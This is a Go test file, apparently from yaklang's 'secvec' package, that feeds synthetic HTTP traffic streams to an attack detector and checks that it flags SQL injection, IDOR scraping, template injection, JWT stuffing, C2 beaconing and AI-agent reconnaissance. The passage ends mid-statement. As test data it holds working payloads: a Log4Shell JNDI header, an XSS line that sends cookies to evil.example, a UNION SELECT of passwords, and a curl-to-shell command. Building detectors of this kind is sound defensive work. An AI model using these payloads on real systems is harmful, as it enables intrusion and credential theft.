// Copyright (c) 2026 yaklang.io
// SPDX-License-Identifier: AGPL-3.0-only OR LicenseRef-Yaklang-Commercial

//go:build minirehs_regions

package secvec

import (
	"bufio"
	"encoding/json"
	"fmt"
	"math"
	"net/netip"
	"os"
	"sort"
	"strconv"
	"strings"
	"testing"
	"time"
)

type trafficWireTLS struct {
	Present         bool   `json:"present"`
	Version         int    `json:"version"`
	CipherCount     int    `json:"cipher_count"`
	ExtensionCount  int    `json:"extension_count"`
	HasGREASE       bool   `json:"has_grease"`
	ALPN            string `json:"alpn"`
	SNI             string `json:"sni"`
	SelfSignedOrBad bool   `json:"self_signed_or_bad"`
}

type trafficWire struct {
	TLS *trafficWireTLS `json:"tls"`
}

type trafficFlow struct {
	ID          string       `json:"id"`
	LatencyMs   float64      `json:"latency_ms"`
	RawRequest  string       `json:"raw_request"`
	RawResponse string       `json:"raw_response"`
	Wire        *trafficWire `json:"wire"`
}

func trafficStatusFromResponse(resp string) int {
	line := resp
	if i := strings.IndexByte(line, '\n'); i >= 0 {
		line = line[:i]
	}
	line = strings.TrimSpace(line)
	parts := strings.Fields(line)
	if len(parts) >= 2 {
		if code, err := strconv.Atoi(parts[1]); err == nil {
			return code
		}
	}
	return 0
}

func trafficTLSInfo(t *trafficWireTLS) *TLSInfo {
	if t == nil || !t.Present {
		return nil
	}
	return &TLSInfo{
		Present:         true,
		Version:         uint16(t.Version),
		CipherCount:     t.CipherCount,
		ExtensionCount:  t.ExtensionCount,
		HasGREASE:       t.HasGREASE,
		ALPN:            t.ALPN,
		SNI:             t.SNI,
		SelfSignedOrBad: t.SelfSignedOrBad,
	}
}

func trafficTestSalt() [32]byte {
	var salt [32]byte
	for i := range salt {
		salt[i] = byte(i*13 + 7)
	}
	return salt
}

func TestRealisticTrafficDatasetHTTPFlowsJSONL(t *testing.T) {
	f, err := os.Open("examples/datasets/http_flows.jsonl")
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()

	var flows []trafficFlow
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 64*1024), 4*1024*1024)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" {
			continue
		}
		var fl trafficFlow
		if err := json.Unmarshal([]byte(line), &fl); err != nil {
			t.Fatalf("parse jsonl line: %v", err)
		}
		if len(fl.RawRequest) == 0 {
			continue
		}
		flows = append(flows, fl)
	}
	if err := sc.Err(); err != nil {
		t.Fatal(err)
	}
	if len(flows) < 10 {
		t.Fatalf("loaded only %d HTTP flows", len(flows))
	}

	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	w := new(HTTPRegionWorkspace)
	defer w.Close()
	salt := trafficTestSalt()
	addr := netip.MustParseAddr("203.0.113.10")
	baseNs := int64(1_700_000_000_000)

	obsByID := make(map[string]StateObservation, len(flows))
	resByID := make(map[string]DetectionResult, len(flows))
	for i, fl := range flows {
		meta := ObserveMeta{
			RecordID:    uint64(i + 1),
			TimestampNs: baseNs + int64(i)*int64(time.Second),
			TenantSalt:  salt,
			ClientAddr:  addr,
			StatusCode:  trafficStatusFromResponse(fl.RawResponse),
			LatencyMs:   fl.LatencyMs,
		}
		if fl.Wire != nil {
			meta.TLS = trafficTLSInfo(fl.Wire.TLS)
		}
		res, obs, err := d.ObserveResultInto([]byte(fl.RawRequest), cfg, nil, w, HTTPInputComplete, meta)
		if err != nil {
			t.Fatalf("%s ObserveResultInto: %v", fl.ID, err)
		}
		obsByID[fl.ID] = obs
		resByID[fl.ID] = res
		v := obs.Vec.Dequantize()
		t.Logf("[dataset] %s status=%d latency=%.0fms alert=%v review=%v flags=%#x enc=%#x | browser=%.3f tls=%.3f auto=%.3f auth=%.3f focusRole=%.2f prose=%.3f sg=%0.3f lfi=%.3f sqli=%.3f gran=%.2f mut=%.2f frame=%.2f",
			fl.ID, meta.StatusCode, fl.LatencyMs, res.Alert, res.Review, obs.Envelope.Flags(), obs.Envelope.EncodingMask(),
			v[DimSVecBrowserNegotiation], v[DimSVecTLSStackCoherence], v[DimSVecAutomationTool], v[DimSVecAuthPresence],
			v[DimSVecFocusLocRole], v[DimSVecGenreProse], v[DimSVecFocusBracketDepth], v[DimSVecCuePathLFI],
			v[DimSVecCueSQLi], v[DimSVecResourceGranularity], v[DimSVecActionMutability], v[DimSVecFramingHPPAnom])
	}

	vec := func(id string) (SVec, StateObservation) {
		obs, ok := obsByID[id]
		if !ok {
			t.Fatalf("missing flow %s", id)
		}
		return obs.Vec.Dequantize(), obs
	}

	if v, obs := vec("flow-01"); v[DimSVecBrowserNegotiation] < .70 ||
		v[DimSVecTLSStackCoherence] < .85 || v[DimSVecAutomationTool] != 0 ||
		obs.Envelope.Flags()&StateFlagMayResolveBenign == 0 {
		t.Fatalf("flow-01 sanity failed: browser=%.3f tls=%.3f auto=%.3f flags=%#x",
			v[DimSVecBrowserNegotiation], v[DimSVecTLSStackCoherence], v[DimSVecAutomationTool], obs.Envelope.Flags())
	}
	if v, _ := vec("flow-02"); math.Abs(float64(v[DimSVecAuthPresence]-1.0)) > .02 ||
		math.Abs(float64(v[DimSVecFocusLocRole]-0.60)) > .02 || v[DimSVecGenreProse] <= .30 {
		t.Fatalf("flow-02 sanity failed: auth=%.3f focusRole=%.2f prose=%.3f",
			v[DimSVecAuthPresence], v[DimSVecFocusLocRole], v[DimSVecGenreProse])
	}
	if v, _ := vec("flow-04"); v[DimSVecAutomationTool] < .90 ||
		math.Abs(float64(v[DimSVecRespErrorAuth]-0.70)) > .02 || v[DimSVecCuePathLFI] <= .20 {
		t.Fatalf("flow-04 sanity failed: auto=%.3f respErr=%.2f lfi=%.3f",
			v[DimSVecAutomationTool], v[DimSVecRespErrorAuth], v[DimSVecCuePathLFI])
	}
	if v, _ := vec("flow-05"); v[DimSVecAutomationTool] < .75 || v[DimSVecBizAuthSensitive] < .80 ||
		math.Abs(float64(v[DimSVecRespErrorAuth]-0.85)) > .02 {
		t.Fatalf("flow-05 sanity failed: auto=%.3f bizAuth=%.3f respErr=%.2f",
			v[DimSVecAutomationTool], v[DimSVecBizAuthSensitive], v[DimSVecRespErrorAuth])
	}
	for _, id := range []string{"flow-06", "flow-07"} {
		v, obs := vec(id)
		if v[DimSVecCueSQLi] < .60 || obs.Envelope.Flags()&StateFlagAlert == 0 ||
			obs.Envelope.Flags()&StateFlagMayResolveBenign != 0 {
			t.Fatalf("%s SQLi sanity failed: sqli=%.3f flags=%#x alert=%v", id, v[DimSVecCueSQLi], obs.Envelope.Flags(), resByID[id].Alert)
		}
	}
	if v, _ := vec("flow-10"); math.Abs(float64(v[DimSVecResourceGranularity]-1.0)) > .02 ||
		v[DimSVecActionMutability] < .45 {
		t.Fatalf("flow-10 sanity failed: gran=%.2f mut=%.2f", v[DimSVecResourceGranularity], v[DimSVecActionMutability])
	}
	if v, obs := vec("flow-12"); v[DimSVecFramingHPPAnom] <= 0 && obs.Envelope.EncodingMask() == 0 &&
		resByID["flow-12"].Coverage.Issues == 0 && (obs.Envelope.Flags()&StateFlagMayResolveBenign == 0 || !resByID["flow-12"].Coverage.Complete) {
		t.Fatalf("flow-12 framing sanity failed: frame=%.2f enc=%#x issues=%#x flags=%#x complete=%v",
			v[DimSVecFramingHPPAnom], obs.Envelope.EncodingMask(), resByID["flow-12"].Coverage.Issues,
			obs.Envelope.Flags(), resByID["flow-12"].Coverage.Complete)
	}
	if v, _ := vec("flow-13"); v[DimSVecTLSStackCoherence] > .20 {
		t.Fatalf("flow-13 TLS mismatch coherence=%.3f want <=0.20", v[DimSVecTLSStackCoherence])
	}
}

type trafficSpec struct {
	stream   string
	tag      string
	raw      string
	status   int
	latency  float64
	addr     string
	tls      *TLSInfo
	timeMs   int64
	recordID uint64
}

type trafficRecord struct {
	spec   trafficSpec
	obs    StateObservation
	refs   StateClusterRefs
	assess StateLiveAssessment
	res    DetectionResult
}

func trafficRawGet(path, host, headers string) string {
	return "GET " + path + " HTTP/1.1\r\nHost: " + host + "\r\n" + headers + "\r\n"
}

func trafficRawPost(path, host, headers, body string) string {
	return "POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\n" + headers +
		"Content-Length: " + strconv.Itoa(len(body)) + "\r\n\r\n" + body
}

func logTrafficCluster(t *testing.T, label string, s StateClusterSummary) {
	t.Helper()
	t.Logf("[cluster] %s view=%d key=%016x count=%d actors=%d routes=%d targets=%d focusVals=%d maxSessIP=%d mono=%.3f benign=%v alert=%d review=%d",
		label, s.View, s.Key, s.Count, s.UniqueActors, s.UniqueRoutes, s.UniqueTargets, s.UniqueFocusVals,
		s.MaxSessionsOnIP, s.IntIDMonotonicRatio, s.MayResolveBenign, s.AlertCount, s.ReviewCount)
	t.Logf("[cluster] %s centroid auth=%.3f browser=%.3f auto=%.3f tls=%.3f paramCnt=%.3f action=%.3f gran=%.3f focusPurity=%.3f focusRole=%.3f quote=%.3f bracket=%.3f decode=%.3f evasion=%.3f cueSQLi=%.3f cueSSTI=%.3f prose=%.3f",
		label, s.Centroid[DimSVecAuthPresence], s.Centroid[DimSVecBrowserNegotiation], s.Centroid[DimSVecAutomationTool],
		s.Centroid[DimSVecTLSStackCoherence], s.Centroid[DimSVecParamCountLog], s.Centroid[DimSVecActionMutability],
		s.Centroid[DimSVecResourceGranularity], s.Centroid[DimSVecFocusScalarPurity], s.Centroid[DimSVecFocusLocRole],
		s.Centroid[DimSVecFocusQuoteImbalance], s.Centroid[DimSVecFocusBracketDepth], s.Centroid[DimSVecDecodeDepth],
		s.Centroid[DimSVecEvasionEncoding], s.Centroid[DimSVecCueSQLi], s.Centroid[DimSVecCueSSTIJNDI], s.Centroid[DimSVecGenreProse])
	t.Logf("[cluster] %s std focusPurity=%.3f quote=%.3f auth=%.3f | peak cueSQLi=%.3f cueXSS=%.3f cueCMDi=%.3f cueLFI=%.3f cueSSTI=%.3f",
		label, s.Std[DimSVecFocusScalarPurity], s.Std[DimSVecFocusQuoteImbalance], s.Std[DimSVecAuthPresence],
		s.Peak[DimSVecCueSQLi], s.Peak[DimSVecCueXSS], s.Peak[DimSVecCueCMDi], s.Peak[DimSVecCuePathLFI], s.Peak[DimSVecCueSSTIJNDI])
	t.Logf("[cluster] %s features[57]=%.3f [76..79]=%.3f/%.3f/%.3f/%.3f [80]=%.3f [82]=%.3f [83]=%.3f [84]=%.3f [85]=%.3f [87]=%.3f [88]=%.3f [91]=%.3f [93]=%.3f [94]=%.3f [95]=%.3f",
		label, s.Features[DimClusterDispClientSketch], s.Features[DimClusterParentDevS1], s.Features[DimClusterParentDevS2], s.Features[DimClusterParentDevS3], s.Features[DimClusterParentDevS4],
		s.Features[DimClusterParentReqShare], s.Features[DimClusterVolumeLog], s.Features[DimClusterRouteDiversity], s.Features[DimClusterTargetDiversity], s.Features[DimClusterFocusValDiversity], s.Features[DimClusterSharedIPSessionLog],
		s.Features[DimClusterIntIDMonotonicity], s.Features[DimClusterAllMayResolveBenign], s.Features[DimClusterIATMeanLog], s.Features[DimClusterIATRegularity], s.Features[DimClusterTimingBeaconAICadence])
}

func trafficFindSummary(snaps []StateClusterSummary, view ClusterViewKind, key uint64) (StateClusterSummary, bool) {
	for i := range snaps {
		if snaps[i].View == view && snaps[i].Key == key {
			return snaps[i], true
		}
	}
	return StateClusterSummary{}, false
}

func TestRealisticTrafficMixedWindowSimulation(t *testing.T) {
	baseMs := int64(1_700_000_000_000)
	var specs []trafficSpec
	add := func(sp trafficSpec) {
		sp.recordID = uint64(len(specs) + 1)
		specs = append(specs, sp)
	}

	// ==================== Stream A: normal multi-user browser/app noise (160) ====================
	uaBrowser := "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36\r\n" +
		"Accept-Language: en-US,en;q=0.9\r\nSec-Fetch-Mode: navigate\r\nAccept: text/html,application/xhtml+xml\r\n"
	for u := 0; u < 8; u++ {
		cookieUser := u < 4
		authOrCookie := fmt.Sprintf("Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.user%02d.signature%02d\r\n", u, u)
		if cookieUser {
			authOrCookie = fmt.Sprintf("Cookie: connect.sid=s%%3Auser%02d%%3D%%3D; _ga=GA1.2.%d.999; theme=light\r\nReferer: https://shop.example.com/catalog\r\n", u, 1000+u)
		}
		for k := 0; k < 20; k++ {
			var raw, tag string
			status := 200
			switch k % 4 {
			case 0:
				raw = trafficRawGet("/static/app.v4.js", "shop.example.com", uaBrowser+authOrCookie)
				tag = "A_static"
			case 1:
				raw = trafficRawGet("/api/v1/catalog?category=books&page=1", "shop.example.com", uaBrowser+authOrCookie)
				tag = "A_catalog"
			case 2:
				path := fmt.Sprintf("/api/v1/orgs/42/orders/%d", 9001+(u%2))
				raw = trafficRawGet(path, "shop.example.com", uaBrowser+authOrCookie)
				if cookieUser {
					tag = "A_order_cookie"
				} else {
					tag = "A_order_bearer"
				}
			case 3:
				body := fmt.Sprintf(`{"item_id":%d,"qty":1}`, 100+u)
				raw = trafficRawPost("/api/v1/cart", "shop.example.com", uaBrowser+authOrCookie+"Content-Type: application/json\r\n", body)
				tag = "A_cart"
			}
			add(trafficSpec{stream: "A", tag: tag, raw: raw, status: status, latency: 20,
				addr: fmt.Sprintf("203.0.113.%d", 50+u), timeMs: baseMs + int64(u*20+k)*int64(120)})
		}
	}

	// ==================== Stream B: wire percent-encoded blind SQLi (8) ====================
	sqliQ := []string{
		"notebook", "notebook%27", "notebook%27%27", "notebook%27+AND+1%3D1--",
		"notebook%27+AND+1%3D2--", "notebook%27+OR+%27a%27%3D%27b",
		"notebook%27%29+AND+77%3D77--", "notebook",
	}
	for i, q := range sqliQ {
		headers := "Cookie: connect.sid=s%3AblindAttacker99%3D\r\n" +
			"User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36\r\n" +
			"Accept: application/json\r\n"
		raw := trafficRawGet("/api/v1/catalog?category=books&q="+q, "shop.example.com", headers)
		add(trafficSpec{stream: "B", tag: "B_sqli", raw: raw, status: 200, latency: 25,
			addr: "198.51.100.21", timeMs: baseMs + 500 + int64(i)*int64(3500)})
	}

	// ==================== Stream C: authenticated nested REST IDOR (48) ====================
	for i := 0; i < 48; i++ {
		headers := "Cookie: connect.sid=s%3AidorScraper77%3D; _ga=GA1.2.555.666\r\n" +
			"User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36\r\n" +
			"Accept: application/json\r\n"
		path := fmt.Sprintf("/api/v1/orgs/42/orders/%d", 10001+i)
		status := 200
		if i%3 != 0 {
			status = 403
		}
		add(trafficSpec{stream: "C", tag: "C_idor", raw: trafficRawGet(path, "api.example.com", headers),
			status: status, latency: 18, addr: "198.51.100.22",
			timeMs: baseMs + 600 + int64(i)*int64(180)})
	}

	// ==================== Stream D: header-borne Log4Shell & Referer SQLi (6) ====================
	for i := 0; i < 6; i++ {
		headers := "Cookie: connect.sid=s%3AheaderAttacker42%3D\r\n"
		if i < 3 {
			headers += "User-Agent: Mozilla/5.0 ${jndi:ldap://198.51.100.99:1389/Exploit}\r\n"
		} else {
			headers += "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36\r\n"
			headers += "Referer: https://shop.example.com/item?id=1%27%20UNION%20SELECT%201,version()--\r\n"
		}
		headers += "Accept: text/html\r\n"
		add(trafficSpec{stream: "D", tag: "D_header", raw: trafficRawGet("/?utm_source=promo", "shop.example.com", headers),
			status: 200, latency: 15, addr: "198.51.100.55",
			timeMs: baseMs + 700 + int64(i)*int64(600)})
	}

	// ==================== Stream E: distributed proxy SSTI wave (36) ====================
	sstiExprs := []string{
		"%7B%7B7*7%7D%7D", "%7B%7B8*9%7D%7D", "%7B%7B9*9%7D%7D",
		"%7B%7B7*%277%27%7D%7D", "%24%7B7*7%7D", "%7B%7Bconfig%7D%7D",
	}
	for i := 0; i < 36; i++ {
		headers := "User-Agent: python-httpx/0.27.0\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n"
		if i%4 == 0 {
			headers += fmt.Sprintf("X-Trace-Id: trace-%02d\r\n", i)
		}
		if i%3 == 1 {
			headers += "Cache-Control: no-cache\r\n"
		}
		path := fmt.Sprintf("/render/preview?tpl=%s&node=%d", sstiExprs[i%len(sstiExprs)], i)
		raw := trafficRawGet(path, "render.example.com", headers)
		add(trafficSpec{stream: "E", tag: "E_proxy", raw: raw, status: 200, latency: 12,
			addr: fmt.Sprintf("10.5.%d.7", i+1), timeMs: baseMs + 800 + int64(i)*int64(700)})
	}

	// ==================== Stream F: single-IP rotating fake-JWT stuffing (36) ====================
	for i := 0; i < 36; i++ {
		token := fmt.Sprintf("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2Vy%dIn0.sig%016x", i, uint64(i)*0x9e3779b97f4a7c15)
		headers := "Authorization: Bearer " + token + "\r\nUser-Agent: python-requests/2.31.0\r\nAccept: application/json\r\n"
		raw := trafficRawGet("/api/v1/account/me", "api.example.com", headers)
		add(trafficSpec{stream: "F", tag: "F_jwt", raw: raw, status: 401, latency: 22,
			addr: "198.51.100.44", timeMs: baseMs + 900 + int64(i)*int64(140)})
	}

	// ==================== Stream G: CMS benign docs + 2 exploit outliers (122) ====================
	type articleBody struct {
		ArticleID int    `json:"article_id"`
		Title     string `json:"title"`
		Content   string `json:"content"`
	}
	cmsTopics := []string{
		"PostgreSQL indexing guide", "HTTP caching strategy", "Go worker pool tuning", "Docker image layering",
		"CSS grid responsive layout", "TLS session ticket rotation", "Structured log correlation", "Zero downtime migrations",
		"Kafka consumer lag monitoring", "Static asset fingerprinting", "Feature flag governance", "Latency percentile analysis",
		"GraphQL query cost control", "Load balancer health probes", "Disaster recovery rehearsals", "Redis eviction tuning",
		"Service mesh retries", "Canary deployment rollback", "OpenTelemetry tracing", "gRPC stream backpressure",
		"WebAssembly plugin sandbox", "Heap profile investigation", "SQL query hint review", "Schema evolution checklist",
		"Cache invalidation patterns", "Postmortem action tracking", "Blue green traffic shifting", "Container CVE scanning",
		"Object storage lifecycle rules", "Queue message deduplication", "Rate limiter token buckets", "Circuit breaker tuning",
		"Database connection pooling", "Distributed lock renewal", "Consistent hashing shards", "Batch job checkpointing",
		"Read replica lag alerts", "Write ahead log retention", "Column store compression", "Full text search analyzers",
		"Message schema registry", "Secret rotation workflows", "Ingress TLS termination", "Sidecar proxy upgrades",
		"Log retention policies", "Metric cardinality limits", "Trace sampling decisions", "Alert fatigue reduction",
		"Chaos experiment scoping", "Synthetic probe coverage", "Deploy artifact signing", "Dependency pinning policy",
		"API version deprecation", "Pagination cursor design", "Idempotency key storage", "Webhook retry backoff",
		"Multi tenant isolation", "Row level security policies", "Encryption key hierarchy", "Audit trail completeness",
	}
	exploitContent := "<script>fetch('https://evil.example/steal?c='+document.cookie)</script>'; UNION SELECT username,password FROM users WHERE '1'='1'; $(curl -s http://198.51.100.9/p.sh|sh); {{7*7}}"
	for i := 0; i < 120; i++ {
		editor := i % 10
		topic := cmsTopics[i%len(cmsTopics)]
		paragraphs := 1 + i%2
		var sb strings.Builder
		fmt.Fprintf(&sb, "# %s Guide (%d)\n\n", topic, i+1)
		for p := 0; p < paragraphs; p++ {
			fmt.Fprintf(&sb, "In this tutorial section %d.%d we review %s and explain how each component works in production applications with careful rollout checks.\n\n", i+1, p+1, topic)
		}
		switch i % 4 {
		case 0:
			fmt.Fprintf(&sb, "```sql\nSELECT id, title FROM articles WHERE author_id = %d;\n```\n\n", 100+i)
		case 1:
			fmt.Fprintf(&sb, "```sql\nSELECT id, title, updated_at FROM articles WHERE category_id = %d AND published = 1;\n```\n\n", 200+i)
		case 2:
			fmt.Fprintf(&sb, "```go\nfunc loadArticle%d(id int) error { return nil }\n```\n\n", i)
		default:
			fmt.Fprintf(&sb, "```yaml\narticle_id: %d\nretries: 3\n```\n\n", 300+i)
		}
		if i%3 == 0 {
			fmt.Fprintf(&sb, "<div class=\"note\">For %s, use a covering index, measure the query plan, and update statistics after bulk imports.</div>\n\n", topic)
		} else if i%3 == 1 {
			sb.WriteString("<div class=\"callout\">Review the deployment checklist and verify cached responses after each schema change.</div>\n\n")
		}
		fmt.Fprintf(&sb, "This article documents the update workflow for %s and reviews the stored procedure step by step for new engineers. Every section explains the script configuration and describes how the application reads and writes records safely.\n", topic)
		if i%2 == 0 {
			fmt.Fprintf(&sb, "Engineers should benchmark the %s path, confirm monitoring alerts, and record the final verification steps for future maintenance.\n", topic)
		}
		cookie := fmt.Sprintf("Cookie: connect.sid=s%%3Aeditor%02d%%3D", editor)
		if i%2 == 0 {
			cookie += fmt.Sprintf("; _ga=GA1.2.%d.%d", 2000+i, 444+editor)
		}
		bodyBytes, err := json.Marshal(articleBody{ArticleID: 20000 + i, Title: fmt.Sprintf("%s Note %d", topic, i+1), Content: sb.String()})
		if err != nil {
			t.Fatal(err)
		}
		headers := cookie + "\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36\r\nContent-Type: application/json\r\n"
		path := "/cms/articles/save"
		if i%3 == 0 {
			path += "?autosave=1"
		}
		raw := trafficRawPost(path, "cms.example.com", headers, string(bodyBytes))
		add(trafficSpec{stream: "G", tag: "G_benign", raw: raw, status: 200, latency: 35,
			addr: "203.0.113.77", timeMs: baseMs + 1000 + int64(i)*int64(90)})
	}
	for i := 0; i < 2; i++ {
		bodyBytes, err := json.Marshal(articleBody{ArticleID: 90001, Title: "x", Content: exploitContent})
		if err != nil {
			t.Fatal(err)
		}
		headers := fmt.Sprintf("Cookie: connect.sid=s%%3Amalicious%d%%3D\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36\r\nContent-Type: application/json\r\n", i)
		raw := trafficRawPost("/cms/articles/save", "cms.example.com", headers, string(bodyBytes))
		add(trafficSpec{stream: "G", tag: "G_exploit", raw: raw, status: 200, latency: 35,
			addr: "203.0.113.77", timeMs: baseMs + 12000 + int64(i)*int64(120)})
	}

	// ==================== Stream H: AI-agent recon cadence & C2 beacon (24) ====================
	aiPaths := []string{
		"/.well-known/openapi.json", "/api/v1/schema", "/graphql", "/admin/config",
		"/api/v1/users", "/api/v1/orders", "/debug/vars", "/actuator/env",
		"/.git/config", "/server-status",
	}
	aiIAT := []int64{1800, 2400, 1900, 3100, 2200, 2700, 2000, 3000, 2100, 2600, 2300}
	aiTime := baseMs + 5000
	for i := 0; i < 12; i++ {
		if i > 0 {
			aiTime += aiIAT[i-1]
		}
		headers := "User-Agent: python-httpx/0.27.0 claude-agent\r\nAccept: application/json\r\n"
		path := aiPaths[i%len(aiPaths)]
		add(trafficSpec{stream: "H_ai", tag: "H_ai", raw: trafficRawGet(path, "target.example.com", headers),
			status: 200, latency: 25, addr: "198.51.100.70", timeMs: aiTime})
	}
	c2TLS := &TLSInfo{Present: true, Version: 0x0303, CipherCount: 4, ExtensionCount: 4,
		HasGREASE: false, ALPN: "http/1.1", SNI: "xk9q2m7z8v4n1p.biz", SelfSignedOrBad: true}
	c2IAT := []int64{5120, 4580, 5440, 4650, 5350, 4720, 5280, 4600, 5400, 4800, 5200, 4700}
	c2Time := baseMs + 6000
	for i := 0; i < 12; i++ {
		if i > 0 {
			c2Time += c2IAT[i-1]
		}
		headers := "User-Agent: Mozilla/5.0\r\nAccept: */*\r\n"
		add(trafficSpec{stream: "H_c2", tag: "H_c2", raw: trafficRawGet("/pixel/sync", "xk9q2m7z8v4n1p.biz", headers),
			status: 200, latency: 30, addr: "203.0.113.88", tls: c2TLS, timeMs: c2Time})
	}

	if len(specs) < 430 {
		t.Fatalf("generated only %d traffic specs", len(specs))
	}
	sort.SliceStable(specs, func(i, j int) bool { return specs[i].timeMs < specs[j].timeMs })

	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	w := new(HTTPRegionWorkspace)
	defer w.Close()
	sc := NewStateClusterer(DefaultStateClusterConfig())
	salt := trafficTestSalt()

	records := make([]trafficRecord, 0, len(specs))
	var (
		inlineB, inlineC, inlineE, inlineF, inlineGOut bool
		inlineHAI, inlineHC2                           bool
		gBenignResolved, gBenignJust, gBenignIdx       int
		gBenignReviewAuto                              int
	)
	for _, sp := range specs {
		meta := ObserveMeta{
			RecordID:    sp.recordID,
			TimestampNs: sp.timeMs * int64(time.Millisecond),
			TenantSalt:  salt,
			ClientAddr:  netip.MustParseAddr(sp.addr),
			TLS:         sp.tls,
			StatusCode:  sp.status,
			LatencyMs:   sp.latency,
		}
		res, obs, err := d.ObserveResultInto([]byte(sp.raw), cfg, nil, w, HTTPInputComplete, meta)
		if err != nil {
			t.Fatalf("ObserveResultInto stream=%s tag=%s: %v", sp.stream, sp.tag, err)
		}
		assess := sc.ObserveLive(obs)
		refs := assess.Refs
		flags := obs.Envelope.Flags()
		if flags&StateFlagAlert != 0 && assess.Action == StateActionAutoResolveBenign {
			t.Fatalf("monotonic safety violated on alert stream=%s tag=%s", sp.stream, sp.tag)
		}
		switch sp.stream {
		case "B":
			if assess.Signals&StateSignalBlindProbe != 0 && assess.Action == StateActionEscalateBlock {
				inlineB = true
			}
		case "C":
			if assess.Signals&StateSignalSequentialIDOR != 0 && assess.Action == StateActionEscalateBlock {
				inlineC = true
			}
		case "E":
			if assess.Signals&StateSignalDistributedCampaign != 0 && assess.Action == StateActionEscalateBlock {
				inlineE = true
			}
		case "F":
			if assess.Signals&StateSignalCredentialStuffing != 0 && assess.Action == StateActionEscalateBlock {
				inlineF = true
			}
		case "G":
			if sp.tag == "G_exploit" && assess.Signals&StateSignalRareRouteOutlier != 0 && assess.Action == StateActionEscalateBlock {
				inlineGOut = true
			}
			if sp.tag == "G_benign" {
				if gBenignIdx >= 2 && assess.RouteMayResolveBenign {
					gBenignResolved++
				}
				if assess.JustResolvedBenign {
					gBenignJust++
				}
				if flags&StateFlagReview != 0 && assess.RouteMayResolveBenign &&
					assess.Signals == 0 && flags&StateFlagAlert == 0 {
					if assess.Action != StateActionAutoResolveBenign {
						t.Fatalf("stream G benign Review packet did not auto-resolve inline: %+v", assess)
					}
					gBenignReviewAuto++
				}
				gBenignIdx++
			}
		case "H_ai":
			if assess.Signals&StateSignalAutomatedCadence != 0 && assess.Action >= StateActionEscalateReview {
				inlineHAI = true
			}
		case "H_c2":
			if assess.Signals&StateSignalAutomatedCadence != 0 && assess.Action >= StateActionEscalateReview {
				inlineHC2 = true
			}
		}
		records = append(records, trafficRecord{spec: sp, obs: obs, refs: refs, assess: assess, res: res})
	}
	if !inlineB || !inlineC || !inlineE || !inlineF || !inlineGOut || !inlineHAI || !inlineHC2 {
		t.Fatalf("inline ObserveLive misses: B=%v C=%v E=%v F=%v Gout=%v Hai=%v Hc2=%v",
			inlineB, inlineC, inlineE, inlineF, inlineGOut, inlineHAI, inlineHC2)
	}
	if gBenignResolved == 0 || gBenignJust != 1 {
		t.Fatalf("stream G benign inline benign resolution: resolvedAfterEditors=%d justResolvedEdges=%d reviewAuto=%d",
			gBenignResolved, gBenignJust, gBenignReviewAuto)
	}

	// Capture keys and diagnostics per stream.
	var (
		aTagObs     = map[string]StateObservation{}
		bKey, cKey  uint64
		dKey        uint64
		eCampKeys   = map[uint64]int{}
		fKey        uint64
		gParentKey  uint64
		hAIKey      uint64
		hC2Key      uint64
		gBenignCamp int
	)
	for i := range records {
		r := &records[i]
		switch r.spec.stream {
		case "A":
			if _, ok := aTagObs[r.spec.tag]; !ok {
				aTagObs[r.spec.tag] = r.obs
			}
		case "B":
			bKey = r.refs.ActorKey
		case "C":
			cKey = r.refs.ActorKey
		case "D":
			dKey = r.refs.ActorKey
		case "E":
			eCampKeys[r.refs.CampaignKey]++
		case "F":
			fKey = r.refs.ActorKey
		case "G":
			gParentKey = r.refs.ParentRouteKey
			if r.spec.tag == "G_benign" && r.refs.CampaignKey != 0 {
				gBenignCamp++
			}
		case "H_ai":
			hAIKey = r.refs.ActorKey
		case "H_c2":
			hC2Key = r.refs.ActorKey
		}
	}
	if aTagObs["A_order_cookie"].Vec.EndpointSoftLSH() != aTagObs["A_order_bearer"].Vec.EndpointSoftLSH() {
		t.Fatalf("Stream A EndpointSoftLSH differs by client metadata: cookie=%02x bearer=%02x",
			aTagObs["A_order_cookie"].Vec.EndpointSoftLSH(), aTagObs["A_order_bearer"].Vec.EndpointSoftLSH())
	}
	t.Logf("[stream-A] same route EndpointSoftLSH cookie=%02x bearer=%02x (identical)",
		aTagObs["A_order_cookie"].Vec.EndpointSoftLSH(), aTagObs["A_order_bearer"].Vec.EndpointSoftLSH())

	snaps := sc.Snapshot(1)
	need := func(label string, view ClusterViewKind, key uint64) StateClusterSummary {
		s, ok := trafficFindSummary(snaps, view, key)
		if !ok {
			t.Fatalf("%s cluster not found view=%d key=%016x", label, view, key)
		}
		logTrafficCluster(t, label, s)
		return s
	}

	// Stream B assertions.
	bCl := need("stream-B-blind-sqli", ClusterViewActor, bKey)
	if math.Abs(float64(bCl.Centroid[DimSVecFocusLocRole]-0.40)) > .02 {
		t.Fatalf("stream B FocusLocRole = %.3f, want query 0.40", bCl.Centroid[DimSVecFocusLocRole])
	}
	if bCl.Std[DimSVecFocusQuoteImbalance] <= .18 || bCl.UniqueFocusVals < 5 || bCl.Peak[DimSVecCueSQLi] <= .25 {
		t.Fatalf("stream B failed: quoteStd=%.3f uniqueFocus=%d peakSQLi=%.3f",
